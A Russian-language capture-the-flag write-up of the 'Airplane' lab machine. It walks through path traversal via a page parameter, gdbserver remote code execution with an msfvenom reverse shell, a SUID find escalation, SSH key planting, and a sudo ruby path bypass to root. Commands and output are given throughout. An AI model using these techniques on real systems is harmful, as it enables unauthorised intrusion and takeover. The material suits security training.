# **Airplane**

![img](images/528e5255_image.png)

# RECON

Подключаю vnp и запускаю сканер портов, для определения версий сервисов и  перечисления открытых портов. Вот и вывод  
</p>

```sql
Nmap scan report for 10.112.154.5
Host is up (0.35s latency).
Not shown: 44793 closed tcp ports (reset), 20739 filtered tcp ports (no-response)
PORT     STATE SERVICE VERSION
22/tcp   open  ssh     OpenSSH 8.2p1 Ubuntu 4ubuntu0.11 (Ubuntu Linux; protocol 2.0)
6048/tcp open  x11?
8000/tcp open  http    Werkzeug httpd 3.0.2 (Python 3.8.10)
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel

```

 Переходим на http порт 8000 на котором висит http web сервер на Werkzeug httpd 3.0.2. 
Чтобы не было ошибок нужно в у себя в dns записях записать ето в /etc/hosts 
</p>

```sql
ip_machie airplane.thm
```

![img](images/40af3fce_image.png)

Меня разу привлекло формирование адреса url `http://airplane.thm:8000/?page=index.html `

Я долго не думаю пробую прописать и отправить такое:
` http://airplane.thm:8000/?page=/../../../../etc/passwd` , далее после успешной обработки запроса сервер предлагает нам загрузить файл к себе. Скачиваем и открываем файл `passwd` :

![img](images/029441c7_image.png)

Содержимое `passwd` : 
</p>

```bash
X$$ ➜ cat passwd             
root:x:0:0:root:/root:/bin/bash
daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin
bin:x:2:2:bin:/bin:/usr/sbin/nologin
sys:x:3:3:sys:/dev:/usr/sbin/nologin
sync:x:4:65534:sync:/bin:/bin/sync
games:x:5:60:games:/usr/games:/usr/sbin/nologin
man:x:6:12:man:/var/cache/man:/usr/sbin/nologin
lp:x:7:7:lp:/var/spool/lpd:/usr/sbin/nologin
mail:x:8:8:mail:/var/mail:/usr/sbin/nologin
news:x:9:9:news:/var/spool/news:/usr/sbin/nologin
uucp:x:10:10:uucp:/var/spool/uucp:/usr/sbin/nologin
proxy:x:13:13:proxy:/bin:/usr/sbin/nologin
www-data:x:33:33:www-data:/var/www:/usr/sbin/nologin
backup:x:34:34:backup:/var/backups:/usr/sbin/nologin
list:x:38:38:Mailing List Manager:/var/list:/usr/sbin/nologin
irc:x:39:39:ircd:/var/run/ircd:/usr/sbin/nologin
gnats:x:41:41:Gnats Bug-Reporting System (admin):/var/lib/gnats:/usr/sbin/nologin
nobody:x:65534:65534:nobody:/nonexistent:/usr/sbin/nologin
```

![img](images/6506bcc6_image.png)

Ураа  у нас вывод passwd! Мы нашли критическую уязвимость**  Path Traversal.**

# **Path Traversal**

> 
**Path Traversal — **это уязвимость безопасности, при которой приложение позволяет обратиться к файлу или папке за пределами разрешённой директории из-за слабой проверки пользовательского ввода

ЕТо наш козырь нужно с его помощью собрать как можно больше информации о нашем сервисе. Но я просто запущу ffuf/feroxbuster для поиска скрытых каталогов и директорий. 
</p>

```bash
ffuf -u "http://airplane.thm:8000/?page=FUZZ" \
     -w /usr/share/seclists/Fuzzing/LFI/LFI-Jhaddix.txt \
     -fs 14
```

Но он вывел только `etc/host` все остальные вернули 500 ошибку и дупликаты /etc/passwd

Благодаря выводу ect/passwd я знаю что в системе в директории /home  есть такие пользователи как:  
</p>

```bash
carlos:x:1000:1000:carlos,,,:/home/carlos:/bin/bash
hudson:x:1001:1001::/home/hudson:/bin/bash
```

![img](images/4d8fc8f0_image.png)

 Я попробовала разведать их страницы домашние, но  мои права не позволяют
</p>

Поетому пробую по пайлод листу из гита прогнать наиболее интерсные файлы и процессы [ Path Traversal](https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/Directory%20Traversal)

Вот и вывод `/proc/self/environ` :

```bash
➜ curl -s "http://airplane.thm:8000/?page=../../../../proc/self/environ" | tr '\0' ' '
LANG=en_US.UTF-8 LC_ADDRESS=tr_TR.UTF-8 LC_IDENTIFICATION=tr_TR.UTF-8 LC_MEASUREMENT=tr_TR.UTF-8 LC_MONETARY=tr_TR.UTF-8 LC_NAME=tr_TR.UTF-8 LC_NUMERIC=tr_TR.UTF-8 LC_PAPER=tr_TR.UTF-8 LC_TELEPHONE=tr_TR.UTF-8 LC_TIME=tr_TR.UTF-8 PATH=/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin:/snap/bin HOME=/home/hudson LOGNAME=hudson USER=hudson SHELL=/bin/bash INVOCATION_ID=0c1d9a7670a24da29346452e7e265393 JOURNAL_STREAM=9:18918 % 
```

Дальше проверяем `/proc/self/cmdline` :

```bash
X$$ ➜ curl -s "http://airplane.thm:8000/?page=../../../../proc/self/cmdline" | tr '\0' ' '
/usr/bin/python3 app.py %   
```

Значит запушено приложение `/usr/bin/python3 app.py` , пробую достучаться до него..но ето бинарный файл и ничего толкового не вышло 
</p>

![img](images/d292ba08_56e5955e-b5a1-494e-8cd9-3f5b45053e0b.png)

Мы знаем что процесс запушен от  `hudson` во  `LOGNAME=hudson USER=hudson SHELL=/bin/bash` , мы знаем название приложения поетому в пишем такой запрос и отпрвляем `proc/self/cwd/app.py`  ** **

> 
**/proc/self/cwd/name_file — **это специальный путь в Linux, который указывает на файл `app.py` в текущей рабочей директории (Current Working Directory) самого запущенного процесса.

Бинго мы получили исходный код файла `app.py `

![img](images/6c1f46d8_image.png)

```bash
 ➜ curl -s "http://airplane.thm:8000/?page=../../../../proc/self/cwd/app.py" | tr '\0' ' '
from flask import Flask, send_file, redirect, render_template, request
import os.path

app = Flask(__name__)

@app.route('/')
def index():
    if 'page' in request.args:
        page = 'static/' + request.args.get('page')

        if os.path.isfile(page):
            resp = send_file(page)
            resp.direct_passthrough = False

            if os.path.getsize(page) == 0:
                resp.headers["Content-Length"]=str(len(resp.get_data()))

            return resp
        
        else:
            return "Page not found"

    else:
        return redirect('http://airplane.thm:8000/?page=index.html', code=302)    

@app.route('/airplane')
def airplane():
    return render_template('airplane.html')

if __name__ == '__main__':
    app.run(host='0.0.0.0', port=8000)%                                 
```

<h1>
POST Exploit 
</h1>

Кажется я застряла немного поетому думаю нужно почитать конфиги Apache и выяснить что висит на порту  `6048/tcp open  x11?`  
</p>

> 
x11 — ето открытый сетевой порт протокола графической системы X Window System (X11), соответствующий дисплею. Риск безопасности в том что при например после команды `xhost +` или запуска без `-nolisten tcp`) сервер X11 может принимать подключения без аутентификации или со слабой проверкой прав.

**Диапазон портов X11:** серверы X11 используют TCP-порты начиная с `6000` по формуле `6000 + N`, где `N` — номер дисплея (`DISPLAY=:N`). Порт `6048` означает дисплей `:48` .
Поетому юзаем следующую команду:  
</p>

```bash
 xdpyinfo -display 10.112.154.5:48
```

Но у меня все зависло и ничего оно не дало…. Пробую подключиться nc 
</p>

```bash
X$$ ➜ nc -v 10.112.154.5 6048 
airplane.thm [10.112.154.5] 6048 (?) open
```

Хм…запускаю nmap для определения версий с помощью nmap: 
</p>

```bash
 nmap -sV -sC -p 6048 --version-intensity 9 10.112.154.5
```

Щука оно просто тоже зависло! 
</p>

![img](images/01fa3c9f_image.png)

Ладно пробую иначе у нас есть возможность чтения  `/proc` , он writeble обычно даже для root процессов, поэтому с помощью LFI можно переборать `/proc/<PID>/cmdline`,  и найти процесс связанный с портом 6048. Использую скрипт bash и пока для перебора  PID возьму диапазон чисел от 0 до 1000, дальше буду увеличиват: 
</p>

```bash
for i in $(seq 1 1000); do
  out=$(curl -s "http://airplane.thm:8000/?page=../../../../proc/$i/cmdline" | tr '\0' ' ')
  if echo "$out" | grep -q "6048"; then
    echo "PID $i: $out"
  fi
done
```

Пару мгновений ииии получила вывод!  
</p>

```bash
PID 530: /usr/bin/gdbserver 0.0.0.0:6048 airplane 
```

На 6048 порту работал какой-то gdbserver! A nmap/service detection ввёл в заблуждение меткой `x11` 
</p>

> 
<span color="default">`gdbserver`</span> — это утилита для удаленной отладки программ, входящая в состав GNU Debugger (GDB). Она запускается на целевой машине (например, на сервере или встраиваемом устройстве) и позволяет разработчику подключаться к ней по сети с другой машины для анализа выполнения кода, чтения памяти и управления процессами.
Сам по себе gdbserver не является вирусом, но его открытый сетевой порт представляет критическую уязвимость (часто приводящую к удаленному выполнению кода — RCE), так как по умолчанию протокол GDB не требует аутентификации.

![img](images/b3012c4a_image.png)

Ищем poc для получения RCE и находим вот его: https://www.exploit-db.com/exploits/50539

Читаем гайд и повторяем в трех шагах:  
</p>

```bash
#1. Generate shellcode with msfvenom:
$ msfvenom -p linux/x64/shell_reverse_tcp LHOST=10.10.10.100 LPORT=4444 PrependFork=true -o rev.bin

#2. Listen with Netcat:
$ nc -nlvp 4444

#3. Run the exploit:
$ python3 {sys.argv[0]} 10.10.10.200:1337 rev.bin
```

Успешно отправляется! 
</p>

```bash
python3 pyt.py 10.112.154.5:6048 rev.bin 
[+] Connected to target. Preparing exploit
[+] Found x64 arch
[+] Sending payload
[*] Pwned!! Check your listener
```

А на соседнем окне прилетает коннект! Ура у нас шелл! 
</p>

```bash
connect to [192.168.184.8] from (UNKNOWN) [10.112.154.5] 50184
id
uid=1001(hudson) gid=1001(hudson) groups=1001(hudson)
```

# LPE  hudson —> carlos

В директории нет user.txt поетому ищем креды и тд для повышения привелегии до `carlos`

```bash
ls -la
total 60
drwx------ 11 hudson hudson 4096 Apr 17  2024 .
drwxr-xr-x 16 hudson hudson 4096 Apr 17  2024 ..
drwx------  2 hudson hudson 4096 Apr 17  2024 dconf
drwx------  3 hudson hudson 4096 Apr 17  2024 evolution
-rw-rw-r--  1 hudson hudson    3 Apr 17  2024 gnome-initial-setup-done
drwx------  3 hudson hudson 4096 Apr 17  2024 gnome-session
drwxr-xr-x  2 hudson hudson 4096 Apr 17  2024 goa-1.0
drwx------  2 hudson hudson 4096 Apr 17  2024 gtk-3.0
drwx------  3 hudson hudson 4096 Apr 17  2024 ibus
-rw-rw-r--  1 hudson hudson  559 Apr 17  2024 monitors.xml
drwxr-xr-x  2 hudson hudson 4096 Apr 17  2024 nautilus
drwx------  2 hudson hudson 4096 Apr 17  2024 pulse
drwx------  2 hudson hudson 4096 Apr 17  2024 update-notifier
-rw-------  1 hudson hudson  633 Apr 17  2024 user-dirs.dirs
-rw-rw-r--  1 hudson hudson    5 Apr 17  2024 user-dirs.locale
pwd
/home/hudson/.config
```

Далее просто закидываю linpeas и жду 
</p>

![img](images/457929cc_image.png)

Нашелся SIUD файл от carlos: 
</p>

```bash
-rwsr-xr-x 1 carlos carlos 313K Feb 18  2020 /usr/bin/find
```

Нам нужно его запустить чтобы выполнить что-то для получения новой оболочки от `carlos`

Подробный гайд вот тут [https://gtfobins.org/gtfobins/find/](https://gtfobins.org/gtfobins/find/) . Мы просто пишем команду для повышения привилегий 
</p>

![img](images/0f5a4c3f_image.png)

```bash
/usr/bin/find . -exec /bin/sh -p \; -quit
############################################
id
uid=1001(hudson) gid=1001(hudson) euid=1000(carlos) groups=1001(hudson)
```

Ураа у нас есть привилегии `carlos` , можно читатать user.txt и сдать флаг! 
</p>

![img](images/4b858f22_image.png)

<h1>
 LPE carlos —> ROOT!
</h1>

Проблема такая что изменён только эффективный UID (euid), реальный UID (ruid) остался hudson. 
</p>

```bash
id
uid=1001(hudson) gid=1001(hudson) euid=1000(carlos) groups=1001(hudson)
```

Поэтому генерурую в ssh  ключ для carlos и подключусь через ssh. 
</p>

```bash
ssh-keygen -t ed25519 -f /tmp/carlos_key -N ""
mkdir -p /home/carlos/.ssh
cat /tmp/carlos_key.pub >> /home/carlos/.ssh/authorized_keys
chmod 700 /home/carlos/.ssh
chmod 600 /home/carlos/.ssh/authorized_keys
```

Далее просто его копируем и сохраняем далее пытаемся войти со своей машины; 
</p>

```bash
cat /tmp/carlos_key
-----BEGIN OPENSSH PRIVATE KEY-----
b3BlbnNzaC1rZXktdjEAAAAABG5vbmUAAAAEbm9uZQAAAAAAAAABAAAAMwAAAAtzc2gtZW
QyNTUxOQAAACCI+N4Xr4yEpMQXtfOWTlTeiXSjzRcx4pEXbXpKaPYxlQAAAJirnu5Wq57u
VgAAAAtzc2gtZWQyNTUxOQAAACCI+N4Xr4yEpMQXtfOWTlTeiXSjzRcx4pEXbXpKaPYxlQ
AAAEA9twQXTx6JKIyIyje/a8vZBn04npoHTAYshV3FoVryhIj43hevjISkxBe185ZOVN6J
dKPNFzHikRdtekpo9jGVAAAAD2h1ZHNvbkBhaXJwbGFuZQECAwQFBg==
-----END OPENSSH PRIVATE KEY-----
```

У себя на машине даем права 600 и подключаемся 
</p>

```bash
 ssh -i carlos_key carlos@10.112.154.5
 ........
carlos@airplane:~$ id
uid=1000(carlos) gid=1000(carlos) groups=1000(carlos),27(sudo)
```

Чекаем `sudo -l`  вывод: 
</p>

```bash
carlos@airplane:~$ sudo -l
Matching Defaults entries for carlos on airplane:
    env_reset, mail_badpass, secure_path=/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin:/snap/bin

User carlos may run the following commands on airplane:
    (ALL) NOPASSWD: /usr/bin/ruby /root/*.rb
```

Мы от root можем запускать `/usr/bin/ruby /root/*.rb` ето значит что оно разрешает выполнять только **файлы ****`.rb`****, находящиеся в директории ****`/root/`**** , **но мы не имеем доступ к root.  Но в `/root/*.rb` проверяется только **начало пути** (`/root/`) и **суффикс** (`.rb`), и не запрещает использовать `..` для выхода из директории. Поетому создаем файл с пайлодом для шелла. 
</p>

```bash
echo 'exec "/bin/sh"' > /tmp/shell.rb
```

Запускаем ruby через sudo с обходом пути 
</p>

```bash
carlos@airplane:~$ echo 'exec "/bin/sh"' > /tmp/shell.rb
carlos@airplane:~$ sudo /usr/bin/ruby /root/../tmp/shell.rb
# id
uid=0(root) gid=0(root) groups=0(root)
```

УРААА МЫ ROOT! Читаем root.txt и сдаем флаг! 
</p>

![img](images/8675d93f_image.png)

